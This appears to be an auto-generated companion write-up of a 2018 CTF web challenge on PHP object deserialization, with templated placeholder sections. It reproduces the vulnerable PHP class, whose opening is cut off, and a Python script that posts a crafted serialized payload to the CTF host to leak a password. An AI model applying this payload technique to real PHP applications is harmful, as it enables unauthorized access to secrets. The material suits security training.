# Serialize (Web)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4A61B89F074B7320`
> Repository: p4-team/ctf
> Original path: 2018-09-13_scs-ctf/web_serialize/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-09-13_scs-ctf/web_serialize/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** 2018 09 13 Scs CTF
**Difficulty:** 

## Description

Public 2018 09 13 scs ctf write-up for Serialize (Web).

## Concept

Public 2018 09 13 scs ctf write-up for Serialize (Web).

## Objective

Reproduce the documented solution for Serialize (Web) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```php
command = $command;
        $this->commandArgs = $commandArgs;
    }

    function __wakeup() {
        foreach($this->commandArgs as $k => $v) {
            $this->commandArgs[$k] = $this->__clearArgs($v);
        }
    }

    function __clearArgs($v) {
        return trim($v);
    }

    function __die($text) {
        die(json_encode(array("text" => $text)));
    }

    function __destruct() {
        if (in_array($this->command, array("print", "showFlag", "showSource"))) {
            @call_user_func_array(array($this, "__" . $this->command), $this->commandArgs);
        } else {
            $this->__die("What do you do?");
        }
    }

    function __print() {
        global $PASSWORD;
        list($showPassword) = func_get_args();
        if ($showPassword == $this->__pack()) {
            $this->__die($PASSWORD);
        }
        $this->__die("Nothing to do. Just passing by.");
    }

    function __pack() {
        return pack("H*", "766676433466787856624046542574234161323453457431525177336325");
    }

    function __showFlag() {
        global $PASSWORD;
        global $FLAG;
        list($password) = func_get_args();
        if ($password === $PASSWORD) {
            $this->__die($FLAG);
        }
        $this->__die("Try again.");
    }

    function __showSource() {
        highlight_file(__FILE__);
    }
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
import requests

payload = '''O:9:"MagicCode":2:{s:18:"\x00MagicCode\x00command";s:5:"print";s:22:"\x00MagicCode\x00commandArgs";a:1:{i:0;s:30:"vfvC4fxxVb@FT%t#Aa24SEt1RQw3c%";}}'''

r = requests.post("https://magic-code.scs.ctf/", verify=False, data={"data": payload.encode('base64')})

print r.content
```

## Source

- Repository: `p4-team/ctf`
- Path: `2018-09-13_scs-ctf/web_serialize/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-09-13_scs-ctf/web_serialize/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
